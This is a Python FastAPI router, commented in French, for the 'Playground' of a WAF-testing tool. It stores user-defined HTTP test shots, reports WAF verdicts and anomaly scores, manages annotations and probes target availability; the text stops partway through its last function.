"""Router LOT-10 : HTTP Playground.

Endpoints :
    POST   /api/playground/shots               — crée un shot (ScenarioVersion + Run)
    GET    /api/playground/shots?limit=N       — historique shots visibles
    GET    /api/playground/shots/{run_id}      — résultat complet d'un shot
    DELETE /api/playground/shots/{run_id}      — soft delete (hidden=True)
    GET    /api/playground/storage             — métriques de stockage
"""
from __future__ import annotations

import json
import uuid
from typing import Optional, Any
import logging

log = logging.getLogger(__name__)

from fastapi import APIRouter, Depends, HTTPException, Request
from fastapi.responses import JSONResponse
from pydantic import BaseModel, Field, field_validator
from sqlalchemy.orm import Session, joinedload
from sqlalchemy import func, select as sa_select, text as sa_text

from backend.infrastructure.db.session import get_db
from backend.infrastructure.db.models import (
    Campaign as CampaignModel,
    FuzzerJob as FuzzerJobModel,
    NormalizedEvent as NormalizedEventModel,
    RawWafEvent as RawWafEventModel,
    Run as RunModel,
    ScenarioVersion as ScenarioVersionModel,
    ScenarioResult as ScenarioResultModel,
    ShotAnnotation as ShotAnnotationModel,
    utcnow,
)
from backend.lib import httpql as httpql_mod
from backend.infrastructure.repositories.campaign_repository import CampaignRepository
from backend.infrastructure.repositories.run_repository import RunRepository
from backend.api.routers.campaigns import require_observability_capacity
from core.domain.exceptions import NotFoundError, ConflictError

router = APIRouter(tags=["playground"])

_PLAYGROUND_CAMPAIGN_NAME = "__playground__"
_MAX_BODY_BYTES = 65536  # 64 Ko


def _problem(status: int, detail: str, type_slug: str = "validation-error") -> JSONResponse:
    return JSONResponse(
        status_code=status,
        media_type="application/problem+json",
        content={
            "type": f"https://waf-playground.local/errors/{type_slug}",
            "title": "Error",
            "status": status,
            "detail": detail,
        },
    )


# ── Schémas ───────────────────────────────────────────────────────────────────

class ShotCreate(BaseModel):
    method: str = Field(..., pattern="^(GET|POST|PUT|DELETE|PATCH)$")
    path: str = Field(..., min_length=1, max_length=2048)
    headers: Optional[dict[str, str]] = None
    body: Optional[str] = None
    target_id: str = "default"

    @field_validator("path")
    @classmethod
    def path_must_be_relative(cls, v: str) -> str:
        if v.startswith(("http://", "https://", "//")):
            raise ValueError("Le chemin doit être relatif (pas une URL absolue)")
        return v


class ShotCreatedResponse(BaseModel):
    run_id: str


class ScenarioResultOut(BaseModel):
    id: str
    scenario_id: str
    execution_id: str
    waf_decision_observed: Optional[str]
    target_behavior_observed: Optional[Any]
    baseline_comparison: Optional[Any]
    observation_provenance: Optional[str]
    sequence_number: Optional[int]
    recorded_at: str


class WafEventOut(BaseModel):
    id: str
    event_type: str
    detection_status: Optional[str]
    action: Optional[str]
    provenance: Optional[str]
    rule_id_normalized: Optional[str]
    severity_normalized: Optional[str]
    waf_mode: Optional[str]
    normalized_at: str


class ShotDetailResponse(BaseModel):
    run_id: str
    status: str
    created_at: str
    completed_at: Optional[str]
    method: str
    path: str
    headers: Optional[dict]
    body: Optional[str]
    results: list[ScenarioResultOut]
    waf_events: list[WafEventOut]
    waf_verdict: Optional[str]  # Verdict natif (audit log WAF) : blocked/detected/unknown ; null si fenêtre ouverte sans événements
    waf_score: Optional[int]    # Score d'anomalie inbound depuis native_data ; null si absent
    collector_frozen: bool      # True = fenêtre de collecte fermée, plus d'événements attendus
    target_id: Optional[str] = None    # identifiant de la target (catalogue)
    target_name: Optional[str] = None  # nom affiché de la target


class ShotListItem(BaseModel):
    run_id: str
    status: str
    created_at: str
    method: str
    path: str
    waf_decision: Optional[str]
    waf_score: Optional[int] = None
    tag: Optional[str] = None
    bookmarked: bool = False
    target_name: Optional[str] = None


class ShotListResponse(BaseModel):
    items: list[ShotListItem]
    total: int
    query_applied: bool = False


class StorageResponse(BaseModel):
    shots_visible: int
    shots_hidden: int
    shots_total: int
    scenario_results_count: int
    scenario_versions_count: int


# ── Schémas targets (F60) ─────────────────────────────────────────────────────

class LastObservation(BaseModel):
    ts: str                              # ISO 8601 UTC du shot
    run_status: str
    observation_provenance: Optional[str] = None
    http_status: Optional[int] = None   # null = backend non atteint niveau HTTP
    attribution: Optional[str] = None   # "waf" | "target" | "unknown" (WHERE, pas WHO)


class TargetOut(BaseModel):
    id: str
    name: str
    default_path: str
    enabled: bool                        # true = configurée dans le catalogue
    activated: bool                      # true = dans PLAYGROUND_ACTIVE_TARGETS (Compose)
    last_observation: Optional[LastObservation] = None


class TargetListResponse(BaseModel):
    targets: list[TargetOut]


class TargetCheckResult(BaseModel):
    target_id: str
    checked_at: str                      # ISO 8601 UTC
    waf_reachable: bool
    target_inferred: Optional[bool]      # None = INCONNUE
    basis: str                           # voir tableau de qualification
    waf_http_status: Optional[int] = None


# ── Helpers ───────────────────────────────────────────────────────────────────

def _get_active_adapter_type(db: Session) -> str:
    """Retourne le type de l'adaptateur actif, ou 'modsecurity-crs' par défaut."""
    from backend.infrastructure.db.models import Adapter as AdapterModel
    adapter = (
        db.query(AdapterModel)
        .filter(AdapterModel.is_active == True)
        .first()
    )
    if adapter:
        return adapter.adapter_type
    return "modsecurity-crs"


def _get_or_create_playground_campaign(db: Session) -> CampaignModel:
    """Singleton __playground__ (type='playground')."""
    obj = db.query(CampaignModel).filter(CampaignModel.name == _PLAYGROUND_CAMPAIGN_NAME).first()
    if obj is not None:
        return obj
    from sqlalchemy.exc import IntegrityError
    obj = CampaignModel(name=_PLAYGROUND_CAMPAIGN_NAME, status="RUNNING", type="playground")
    db.add(obj)
    try:
        db.flush()
        db.refresh(obj)
    except IntegrityError:
        db.rollback()
        obj = db.query(CampaignModel).filter(CampaignModel.name == _PLAYGROUND_CAMPAIGN_NAME).first()
    return obj


def _scenario_version_id_from_run(db: Session, run_obj: RunModel) -> Optional[ScenarioVersionModel]:
    if not run_obj.corpus_hash:
        return None
    return db.get(ScenarioVersionModel, run_obj.corpus_hash)


def _parse_payload(sv: ScenarioVersionModel) -> dict:
    try:
        return json.loads(sv.payload_data)
    except (ValueError, TypeError):
        return {}


def _get_active_target_ids() -> set[str]:
    """IDs des targets activées via PLAYGROUND_ACTIVE_TARGETS. default toujours inclus."""
    import os
    active_env = os.environ.get("PLAYGROUND_ACTIVE_TARGETS", "").strip()
    ids = {s.strip() for s in active_env.split(",") if s.strip()}
    ids.add("default")
    return ids


def _fetch_last_observation(
    db: Session, campaign_id: str, target_id: str
) -> Optional[LastObservation]:
    """Dernière observation qualifiée pour une target dans la campagne playground.

    Retourne None si aucun shot n'existe (pas "Jamais observé" — le frontend choisit le label).
    Requête LIKE sur payload_data : dépend du formatage json.dumps (espace après :),
    stable en CPython V1. target_id validé par [a-z0-9-]+ dans le catalogue.
    """
    import os as _os
    sv_ids = [
        row.id
        for row in db.query(ScenarioVersionModel.id).filter(
            ScenarioVersionModel.payload_data.like(f'%"target_id": "{target_id}"%'),
            ScenarioVersionModel.category == "playground",
        ).all()
    ]
    if not sv_ids:
        return None

    run = (
        db.query(RunModel)
        .filter(
            RunModel.campaign_id == campaign_id,
            RunModel.corpus_hash.in_(sv_ids),
            RunModel.hidden == False,  # noqa: E712
        )
        .order_by(RunModel.created_at.desc())
        .first()
    )
    if run is None:
        return None

    sr = (
        db.query(ScenarioResultModel)
        .filter(ScenarioResultModel.run_id == run.id)
        .first()
    )

    http_status: Optional[int] = None
    attribution: Optional[str] = None
    if sr and sr.target_behavior_observed:
        try:
            tb = json.loads(sr.target_behavior_observed)
            http_status = tb.get("http_status")
            if sr.observation_provenance == "connection-error":
                # attribution = WHERE l'échec s'est produit, pas qui en est responsable
                failed_url = tb.get("failed_url", "")
                waf_url = _os.environ.get("WAF_URL", "")
                if waf_url and failed_url.startswith(waf_url):
                    attribution = "waf"
                elif failed_url:
                    attribution = "target"
                else:
                    attribution = "unknown"
        except (ValueError, TypeError):
            pass

    return LastObservation(
        ts=run.created_at,
        run_status=run.status,
        observation_provenance=sr.observation_provenance if sr else None,
        http_status=http_status,
        attribution=attribution,
    )


# ── Routes ────────────────────────────────────────────────────────────────────

@router.post(
    "/playground/shots",
    response_model=ShotCreatedResponse,
    status_code=201,
    dependencies=[Depends(require_observability_capacity)],
)
async def create_shot(payload: ShotCreate, request: Request, db: Session = Depends(get_db)):
    """Crée un shot Playground : 1 ScenarioVersion + 1 Run sur __playground__."""
    # Blocage F76 : bascule en cours ou moteur en état inconnu
    from backend.infrastructure.repositories.adapter_repository import AdapterRepository
    _ar = AdapterRepository(db)
    if _ar.any_switch_engaging():
        return _problem(409, "Bascule de moteur en cours, shot non autorisé", "switch-engaging")
    if _ar.any_switch_failed():
        return _problem(409, "Moteur WAF en état inconnu, vérifiez la console", "switch-failed")
    from backend.api.routers.waf_config import _get_waf_uncertain, _get_waf_ack_volume_path
    _uncertain = _get_waf_uncertain(db, _get_waf_ack_volume_path())
    if _uncertain:
        return _problem(409, f"Config WAF incertaine (COMPENSATION_FAILED op_id={_uncertain.id}). Appliquez une config connue pour rétablir l'état avant d'utiliser le Playground.", "waf-config-uncertain")

    # Validation taille corps
    if payload.body is not None and len(payload.body.encode("utf-8")) > _MAX_BODY_BYTES:
        return _problem(413, "Corps trop volumineux (limite 64 Ko)", "payload-too-large")

    # Résolution de la target depuis le catalogue (F38)
    catalogue = request.app.state.target_catalogue
    target = catalogue.get(payload.target_id)
    active_ids = _get_active_target_ids()
    if target is None or not target.enabled or (active_ids is not None and target.id not in active_ids):
        return _problem(400, f"Target inconnue ou non activée : {payload.target_id!r}", "unknown-target")

    # Snapshot immuable de la target (stocké dans payload_data pour traçabilité)
    target_snapshot = {
        "target_id": target.id,
        "target_name": target.name,
        "waf_vhost": target.waf_vhost,
        "baseline_url": target.baseline_url,
        "image": target.image,
        "version": target.version,
    }

    adapter_type = _get_active_adapter_type(db)
    if not adapter_type:
        return _problem(400, "Aucun adaptateur WAF actif. Enregistrez un adaptateur avant d'envoyer un shot.", "no-active-adapter")
    campaign = _get_or_create_playground_campaign(db)

    # ScenarioVersion (category='playground')
    scenario_id = str(uuid.uuid4())
    payload_data = json.dumps({
        "method": payload.method,
        "path": payload.path,
        "headers": payload.headers or {},
        "body": payload.body,
        "target_snapshot": target_snapshot,
    })
    # content_hash = hash du payload_data pour respecter la contrainte modèle
    import hashlib
    content_hash = hashlib.sha256(payload_data.encode()).hexdigest()

    sv = ScenarioVersionModel(
        scenario_id=scenario_id,
        version="playground",
        content_hash=content_hash,
        category="playground",
        difficulty=None,
        objective="Playground shot — exploration libre",
        expected_behavior="Résultat dual-path WAF + baseline",
        payload_data=payload_data,
        owasp_ref=None,
    )
    db.add(sv)
    db.flush()
    db.refresh(sv)

    # Run sur __playground__, corpus_hash = scenario_version.id
    run_obj = RunModel(
        campaign_id=campaign.id,
        adapter_type=adapter_type,
        execution_path="A",
        corpus_hash=sv.id,  # pointeur vers ScenarioVersion
        status="PENDING",
    )
    db.add(run_obj)
    db.flush()
    db.refresh(run_obj)

    # Auto-transition PENDING → ADAPTER_READY pour que le runner pick it up.
    # Les champs de qualification (WAF_IMAGE_DIGEST, etc.) sont nullable dans RunSnapshot :
    # la transition réussit même s'ils sont absents (cas normal en mode Playground hors qualification).
    from backend.infrastructure.repositories.run_repository import RunRepository as RR
    from backend.api.routers.waf_config import read_current_waf_config_data
    run_repo = RR(db)
    try:
        run_repo.transition_to_adapter_ready(run_obj.id, config_data=read_current_waf_config_data())
    except Exception as exc:
        log.error(
            "Transition PENDING→ADAPTER_READY échouée pour le shot %s : %s — "
            "le shot reste PENDING et ne sera pas exécuté.",
            run_obj.id, exc,
        )
        # On ne lève pas : le shot est créé mais bloqué, le runner ne le verra pas.
        # C'est préférable à rollback : le shot est visible dans l'historique avec PENDING.

    db.commit()
    return ShotCreatedResponse(run_id=run_obj.id)


@router.post("/playground/shots/{run_id}/cancel", status_code=200)
async def cancel_shot(run_id: str, db: Session = Depends(get_db)):
    """Annule un shot PENDING ou ADAPTER_READY → CANCELLED.

    - PENDING / ADAPTER_READY : transition → CANCELLED immédiate.
    - RUNNING : refusé (409) — le délai d'exécution (heartbeat expiry 90 s) prendra le relais.
    - Terminal : refusé (409) — le shot est déjà dans un état final.
    """
    _TERMINAL = {"COMPLETED", "FAILED", "INTERRUPTED", "CANCELLED"}
    obj = db.get(RunModel, run_id)
    if obj is None:
        return _problem(404, f"Shot {run_id!r} introuvable.", "not-found")
    if obj.status in _TERMINAL:
        return _problem(409, f"Shot déjà terminal ({obj.status}) — annulation impossible.", "already-terminal")
    if obj.status == "RUNNING":
        return _problem(
            409,
            "Shot en cours d'exécution — annulation non supportée. "
            "Le délai d'exécution (heartbeat expiry) finalisera le shot automatiquement.",
            "running-not-cancellable",
        )
    # PENDING ou ADAPTER_READY → CANCELLED
    obj.status = "CANCELLED"
    obj.completed_at = utcnow()
    db.commit()
    return {"run_id": run_id, "status": "CANCELLED"}


@router.get("/playground/shots", response_model=ShotListResponse)
async def list_shots(limit: int = 20, q: Optional[str] = None, db: Session = Depends(get_db)):
    """Historique des shots visibles (hidden=False), tri created_at DESC.

    Paramètre optionnel q : filtre HTTPQL (D-58).
    Cap fetch : 500 shots maximum pour le filtrage Python.
    """
    campaign = db.query(CampaignModel).filter(CampaignModel.name == _PLAYGROUND_CAMPAIGN_NAME).first()
    if campaign is None:
        return ShotListResponse(items=[], total=0, query_applied=False)

    # Validation syntaxe HTTPQL avant fetch
    parsed_q = None
    if q and q.strip():
        try:
            parsed_q = httpql_mod.parse(q)
        except httpql_mod.HttpqlSyntaxError as exc:
            raise HTTPException(status_code=400, detail=str(exc))

    # Fetch cap 500 (HTTPQL) ou limit normal (sans filtre)
    fetch_limit = 500 if parsed_q is not None else limit
    runs = (
        db.query(RunModel)
        .filter(RunModel.campaign_id == campaign.id, RunModel.hidden == False)
        .order_by(RunModel.created_at.desc())
        .limit(fetch_limit)
        .all()
    )

    if not runs:
        return ShotListResponse(items=[], total=0, query_applied=parsed_q is not None)

    run_ids = [r.id for r in runs]

    # Batch : premier ScenarioResult par run_id
    first_results: dict[str, ScenarioResultModel] = {}
    for sr in (
        db.query(ScenarioResultModel)
        .filter(ScenarioResultModel.run_id.in_(run_ids))
        .all()
    ):
        if sr.run_id not in first_results:
            first_results[sr.run_id] = sr

    # Batch : payload (ScenarioVersion) via corpus_hash
    sv_ids = [r.corpus_hash for r in runs if r.corpus_hash]
    sv_map: dict[str, ScenarioVersionModel] = {}
    if sv_ids:
        for sv in db.query(ScenarioVersionModel).filter(ScenarioVersionModel.id.in_(sv_ids)).all():
            sv_map[sv.id] = sv

    # Batch : score depuis NormalizedEvent + RawWafEvent (uniquement si filtre HTTPQL)
    score_map: dict[str, Optional[int]] = {}
    if parsed_q is not None:
        from sqlalchemy.orm import joinedload as _joinedload
        for ne in (
            db.query(NormalizedEventModel)
            .options(_joinedload(NormalizedEventModel.raw_waf_event))
            .filter(NormalizedEventModel.run_id.in_(run_ids))
            .all()
        ):
            if ne.run_id not in score_map and ne.raw_waf_event and ne.raw_waf_event.raw_data:
                try:
                    raw = json.loads(ne.raw_waf_event.raw_data)
                    for key in ("TX:anomaly_score", "anomaly_score"):
                        v = raw.get(key)
                        if isinstance(v, int) and 0 <= v <= 999999:
                            score_map[ne.run_id] = v
                            break
                except (ValueError, TypeError):
                    pass

    # Batch : rule_ids depuis NormalizedEvent (pour filtre rule.id)
    rule_ids_map: dict[str, list[str]] = {}
    if parsed_q is not None:
        for ne in (
            db.query(NormalizedEventModel.run_id, NormalizedEventModel.rule_id_normalized)
            .filter(NormalizedEventModel.run_id.in_(run_ids), NormalizedEventModel.rule_id_normalized.isnot(None))
            .all()
        ):
            rule_ids_map.setdefault(ne.run_id, [])
            if ne.rule_id_normalized:
                rule_ids_map[ne.run_id].append(ne.rule_id_normalized)

    # Batch : annotations
    annotations_map: dict[str, ShotAnnotationModel] = {}
    for ann in (
        db.query(ShotAnnotationModel)
        .filter(ShotAnnotationModel.run_id.in_(run_ids))
        .all()
    ):
        annotations_map[ann.run_id] = ann

    # Construire les items
    items = []
    for r in runs:
        sv = sv_map.get(r.corpus_hash) if r.corpus_hash else None
        p = _parse_payload(sv) if sv else {}
        sr = first_results.get(r.id)
        ann = annotations_map.get(r.id)
        score = score_map.get(r.id)

        target_snapshot = p.get("target_snapshot") or {}
        item = ShotListItem(
            run_id=r.id,
            status=r.status,
            created_at=r.created_at,
            method=p.get("method", "?"),
            path=p.get("path", "?"),
            waf_decision=sr.waf_decision_observed if sr else None,
            waf_score=score,
            tag=ann.tag if ann else None,
            bookmarked=bool(ann.bookmarked) if ann else False,
            target_name=target_snapshot.get("target_name"),
        )
        items.append(item)

    # Appliquer le filtre HTTPQL si présent
    if parsed_q is not None:
        filtered = []
        for item in items:
            run_id = item.run_id
            record = {
                "verdict": item.waf_decision,
                "method": item.method,
                "path": item.path,
                "score": item.waf_score,
                "rule_ids": rule_ids_map.get(run_id, []),
                "tag": item.tag,
                "bookmarked": item.bookmarked,
            }
            try:
                if httpql_mod.evaluate(parsed_q, record):
                    filtered.append(item)
            except Exception:
                pass  # record malformé → exclusion silencieuse
        items = filtered

    total = len(items)
    items = items[:limit]

    return ShotListResponse(items=items, total=total, query_applied=parsed_q is not None)


# ── T-13-B : Annotations ─────────────────────────────────────────────────────

class AnnotationUpsert(BaseModel):
    tag: Optional[str] = None
    note: Optional[str] = None
    bookmarked: Optional[bool] = None

    @field_validator("tag")
    @classmethod
    def tag_must_be_valid(cls, v):
        if v is not None and v not in ("red", "yellow", "green"):
            raise ValueError("tag doit être 'red', 'yellow' ou 'green'")
        return v


class AnnotationOut(BaseModel):
    run_id: str
    tag: Optional[str]
    note: Optional[str]
    bookmarked: bool
    created_at: str
    updated_at: str


def _get_playground_run(run_id: str, db: Session):
    """Retourne le Run s'il appartient à __playground__ et n'est pas caché. Sinon None."""
    run_obj = db.get(RunModel, run_id)
    if run_obj is None or run_obj.hidden:
        return None
    campaign = db.get(CampaignModel, run_obj.campaign_id)
    if campaign is None or getattr(campaign, "type", "technical") != "playground":
        return None
    return run_obj


@router.put("/playground/shots/{run_id}/annotation", response_model=AnnotationOut)
async def upsert_annotation(run_id: str, payload: AnnotationUpsert, db: Session = Depends(get_db)):
    """Upsert de l'annotation d'un shot (D-59)."""
    run_obj = _get_playground_run(run_id, db)
    if run_obj is None:
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    ann = db.get(ShotAnnotationModel, run_id)
    now = utcnow()
    if ann is None:
        ann = ShotAnnotationModel(
            run_id=run_id,
            tag=payload.tag,
            note=payload.note,
            bookmarked=1 if payload.bookmarked else 0,
            created_at=now,
            updated_at=now,
        )
        db.add(ann)
    else:
        if payload.tag is not None or "tag" in payload.model_fields_set:
            ann.tag = payload.tag
        if payload.note is not None or "note" in payload.model_fields_set:
            ann.note = payload.note
        if payload.bookmarked is not None:
            ann.bookmarked = 1 if payload.bookmarked else 0
        ann.updated_at = now

    db.commit()
    db.refresh(ann)
    return AnnotationOut(
        run_id=ann.run_id,
        tag=ann.tag,
        note=ann.note,
        bookmarked=bool(ann.bookmarked),
        created_at=ann.created_at,
        updated_at=ann.updated_at,
    )


@router.delete("/playground/shots/{run_id}/annotation", status_code=200)
async def delete_annotation(run_id: str, db: Session = Depends(get_db)):
    """Supprime l'annotation d'un shot (remise à zéro, ligne conservée — D-59)."""
    run_obj = _get_playground_run(run_id, db)
    if run_obj is None:
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    now = utcnow()
    ann = db.get(ShotAnnotationModel, run_id)
    if ann is None:
        # Idempotent : créer une ligne vide
        ann = ShotAnnotationModel(
            run_id=run_id,
            tag=None, note=None, bookmarked=0,
            created_at=now, updated_at=now,
        )
        db.add(ann)
    else:
        ann.tag = None
        ann.note = None
        ann.bookmarked = 0
        ann.updated_at = now

    db.commit()
    return {"ok": True, "run_id": run_id}


@router.get("/playground/shots/{run_id}", response_model=ShotDetailResponse)
async def get_shot(run_id: str, db: Session = Depends(get_db)):
    """Résultat complet d'un shot. 404 si hidden ou pas un shot playground."""
    run_obj = db.get(RunModel, run_id)
    if run_obj is None:
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    # Vérifier que c'est bien un shot playground
    campaign = db.get(CampaignModel, run_obj.campaign_id)
    if campaign is None or getattr(campaign, 'type', 'technical') != 'playground':
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    if run_obj.hidden:
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    sv = _scenario_version_id_from_run(db, run_obj)
    p = _parse_payload(sv) if sv else {}

    results_rows = (
        db.query(ScenarioResultModel)
        .filter(ScenarioResultModel.run_id == run_id)
        .all()
    )

    results = []
    for r in results_rows:
        # target_behavior_observed et baseline_comparison peuvent être des JSON strings
        def _parse_json_field(v):
            if v is None:
                return None
            if isinstance(v, str):
                try:
                    return json.loads(v)
                except (ValueError, TypeError):
                    return v
            return v

        results.append(ScenarioResultOut(
            id=r.id,
            scenario_id=r.scenario_id,
            execution_id=r.execution_id,
            waf_decision_observed=r.waf_decision_observed,
            target_behavior_observed=_parse_json_field(r.target_behavior_observed),
            baseline_comparison=_parse_json_field(r.baseline_comparison),
            observation_provenance=r.observation_provenance,
            sequence_number=r.sequence_number,
            recorded_at=r.recorded_at,
        ))

    # Événements WAF natifs (audit log collecteur) — dénormalisés par run_id depuis LOT-06.
    native_events = list(db.scalars(
        sa_select(NormalizedEventModel)
        .options(joinedload(NormalizedEventModel.raw_waf_event))
        .where(NormalizedEventModel.run_id == run_id)
        .order_by(NormalizedEventModel.normalized_at, NormalizedEventModel.id)
    ))

    # Calcul du verdict natif : même logique que _enriched_observation() dans observability.py.
    # Un HTTP 403 runner-inféré ne constitue pas une preuve de blocage WAF.
    # Seule une entrée dans l'audit log natif constitue une preuve certifiée.
    #
    # Règles (F67) :
    #   - Événements WAF présents → verdict calculé sur ces événements
    #   - Pas d'événements, collector_frozen=False → null (en attente)
    #   - Pas d'événements, collector_frozen=True → "unknown" (absence de preuve ≠ preuve d'absence)
    collector_frozen_flag: bool = bool(run_obj.collector_frozen)
    waf_verdict: Optional[str] = None
    if native_events:
        has_blocked = any(e.event_type == "request_blocked" for e in native_events)
        any_detection = any(
            e.detection_status == "detected" or e.event_type == "request_blocked"
            for e in native_events
        )
        if has_blocked:
            waf_verdict = "blocked"
        elif any_detection:
            waf_verdict = "detected"
        else:
            waf_verdict = "unknown"
    elif collector_frozen_flag:
        # Fenêtre fermée sans aucun événement WAF : incertitude explicite.
        # "unknown" plutôt que "allowed" : absence de détection ≠ preuve que le WAF a laissé passer.
        waf_verdict = "unknown"

    # Score d'anomalie inbound : extrait de native_data (TX:anomaly_score ou anomaly_score).
    # Seule la valeur entière préservée par normalize_envelope() est lue ; aucune donnée brute exposée.
    waf_score: Optional[int] = None
    for e in native_events:
        rwe = e.raw_waf_event
        if rwe and rwe.raw_data:
            try:
                raw = json.loads(rwe.raw_data)
                for key in ("TX:anomaly_score", "anomaly_score"):
                    v = raw.get(key)
                    if isinstance(v, int) and 0 <= v <= 999999:
                        waf_score = v
                        break
            except (ValueError, TypeError):
                pass
        if waf_score is not None:
            break

    target_snapshot = p.get("target_snapshot") or {}

    waf_events_out = [
        WafEventOut(
            id=e.id,
            event_type=e.event_type,
            detection_status=e.detection_status,
            action=e.action,
            provenance=e.provenance,
            rule_id_normalized=e.rule_id_normalized,
            severity_normalized=e.severity_normalized,
            waf_mode=e.waf_mode,
            normalized_at=e.normalized_at,
        )
        for e in native_events
    ]

    return ShotDetailResponse(
        run_id=run_id,
        status=run_obj.status,
        created_at=run_obj.created_at,
        completed_at=run_obj.completed_at,
        method=p.get("method", "?"),
        path=p.get("path", "?"),
        headers=p.get("headers"),
        body=p.get("body"),
        results=results,
        waf_events=waf_events_out,
        waf_verdict=waf_verdict,
        waf_score=waf_score,
        collector_frozen=collector_frozen_flag,
        target_id=target_snapshot.get("target_id"),
        target_name=target_snapshot.get("target_name"),
    )


@router.delete("/playground/shots/{run_id}", status_code=200)
async def delete_shot(run_id: str, db: Session = Depends(get_db)):
    """Soft delete : hidden=True. 409 si PENDING/RUNNING. 404 si déjà masqué."""
    run_obj = db.get(RunModel, run_id)
    if run_obj is None:
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    campaign = db.get(CampaignModel, run_obj.campaign_id)
    if campaign is None or getattr(campaign, 'type', 'technical') != 'playground':
        return _problem(404, f"Shot {run_id} introuvable", "not-found")

    if run_obj.hidden:
        return _problem(404, f"Shot {run_id} déjà masqué", "not-found")

    if run_obj.status in {"PENDING", "ADAPTER_READY", "RUNNING"}:
        return _problem(409, f"Shot {run_id} en cours ({run_obj.status}), suppression impossible", "conflict")

    run_obj.hidden = True
    db.commit()
    return {"ok": True, "run_id": run_id}


@router.get("/playground/targets", response_model=TargetListResponse)
async def list_targets(
    request: Request,
    scope: Optional[str] = None,
    db: Session = Depends(get_db),
):
    """Retourne les targets du catalogue.

    Sans paramètre : uniquement les targets enabled=true ET activées (PLAYGROUND_ACTIVE_TARGETS).
    scope=all : toutes les targets déclarées, y compris enabled=false (Administration).
    Chaque entry inclut enabled, activated et la dernière observation qualifiée.
    """
    catalogue = request.app.state.target_catalogue
    active_ids = _get_active_target_ids()

    if scope == "all":
        targets_list = catalogue.list_all()
    else:
        targets_list = [t for t in catalogue.list_enabled() if t.id in active_ids]

    campaign = (
        db.query(CampaignModel)
        .filter(CampaignModel.name == _PLAYGROUND_CAMPAIGN_NAME)
        .first()
    )

    out: list[TargetOut] = []
    for t in targets_list:
        last_obs = _fetch_last_observation(db, campaign.id, t.id) if campaign else None
        out.append(TargetOut(
            id=t.id,
            name=t.name,
            default_path=t.default_path,
            enabled=t.enabled,
            activated=t.id in active_ids,
            last_observation=last_obs,
        ))

    return TargetListResponse(targets=out)


@router.get("/playground/targets/{target_id}/check", response_model=TargetCheckResult)
async def check_target(target_id: str, request: Request):
    """Probe on-demand de la disponibilité d'une cible via le WAF.

    Déclenché à l'ouverture du Playground ou lors d'un changement de cible.
    Aucun Run ni ScenarioResult créé. User-Agent: waf-playground-probe/1 (filtrable).
    Chemin réseau : même WAF_URL que GET /waf/health (déjà autorisé).
    Cache TTL 30 s dans app.state.target_check_cache (dict remplacé à l'invalidation).
    """
    import os, time, asyncio, httpx

    catalogue = request.app.state.target_catalogue
    target = catalogue.get(target_id)
    if target is None or not target.enabled:
        raise HTTPException(status_code=404, detail=f"Target inconnue : {target_id!r}")

    active_ids = _get_active_target_ids()
    if target_id not in active_ids:
        raise HTTPException(
            status_code=409,
            detail=f"Target non activée (absente de PLAYGROUND_ACTIVE_TARGETS) : {target_id!r}",
        )

    # Cache TTL 30 s — le dict peut être remplacé par _invalidate_target_check_cache.
    # On lit et capture la référence courante avant le thread : si le cache est remplacé
    # pendant la probe, le résultat est écrit dans l'ancien dict (déréférencé) → pas mis en cache.
    cache: dict = getattr(request.app.state, "target_check_cache", None)
    if cache is None:
        cache = {}
        request.app.state.target_check_cache = cache

    now = time.monotonic()
    cached = cache.get(target_id)
    if cached and now - cached["mono"] < 30:
        return cached["result"]

    waf_url = os.environ.get("WAF_URL", "https://waf:443")
    tls_ca = os.environ.get("TLS_CA", "")
    verify = tls_ca if tls_ca else True
    probe_url = f"{waf_url}{target.default_path}"
    headers = {"Host": target.waf_vhost, "User-Agent": "waf-playground-probe/1"}
    cache_ref = cache  # référence locale au dict courant, stable même si le dict est remplacé

    def _do_probe() -> TargetCheckResult:
        ts = utcnow()
        try:
            with httpx.Client(verify=verify, timeout=5.0, trust_env=False) as client:
                resp = client.head(probe_url, headers=headers, follow_redirects=False)
            status = resp.status_code
            if status in (502, 504):
                basis, inferred = "gateway_error", False
            elif 200 <= status < 300:
                basis, inferred = "http_success", True
            elif 300 <= status < 400:
                basis, inferred = "http_redirect", True
            elif status == 403:
                basis, inferred = "http_forbidden", None
            elif status == 405:
                basis, inferred = "head_not_allowed", None
            elif 400 <= status < 500:
                basis, inferred = "http_client_error", None
            else:
                basis, inferred = "server_error", None
            result = TargetCheckResult(
                target_id=target_id, checked_at=ts,
                waf_reachable=True, target_inferred=inferred,
                basis=basis, waf_http_status=status,
            )
        except httpx.TimeoutException:
            result = TargetCheckResult(
                target_id=target_id, checked_at=ts,
                waf_reachable=False, target_inferred=None,
                basis="waf_timeout", waf_http_status=None,
            )
        except httpx.ConnectError:
            result = TargetCheckResult(
                target_id=target_id, checked_at=ts,
                waf_reachable=False, target_inferred=None,
                basis="waf_unreachable", waf_http_status=None,
            )
        # Écriture dans cache_ref : si le cache a été remplacé pendant la probe,
        # cache_ref pointe vers l'ancien dict (déréférencé) → résultat non servi.
        cache_ref[target_id] = {"result": result, "mono": now}
        return result

    return await asyncio.to_thread(_do_probe)


@router.get("/playground/storage", response_model=StorageResponse)
async def get_storage(db: Session = Depends(get_db)):
    """Métriques de stockage du Playground."""
    campaign = db.query(CampaignModel).filter(CampaignModel.name == _PLAYGROUND_CAMPAIGN_NAME).first()
    if campaign is None:
        return StorageResponse(
            shots_visible=0, shots_hidden=0, shots_total=0,
            scenario_results_count=0, scenario_versions_count=0,
        )

    shots_visible = (
        db.query(func.count(RunModel.id))
        .filter(RunModel.campaign_id == campaign.id, RunModel.hidden == False)
        .scalar()
    ) or 0

    shots_hidden = (
        db.query(func.count(RunModel.id))
        .filter(RunModel.campaign_id == campaign.id, RunModel.hidden == True)
        .scalar()
    ) or 0

    # ScenarioResults pour tous les runs du playground
    run_ids_subq = (
        db.query(RunModel.id)
        .filter(RunModel.campaign_id == campaign.id)
        .subquery()
    )
    sr_count = (
        db.query(func.count(ScenarioResultModel.id))
        .filter(ScenarioResultModel.run_id.in_(run_ids_subq))
        .scalar()
    ) or 0

    # ScenarioVersions (category='playground')
    sv_count = (
        db.query(func.count(ScenarioVersionModel.id))
        .filter(ScenarioVersionModel.category == "playground")
        .scalar()
    ) or 0

    return StorageResponse(
        shots_visible=shots_visible,
        shots_hidden=shots_hidden,
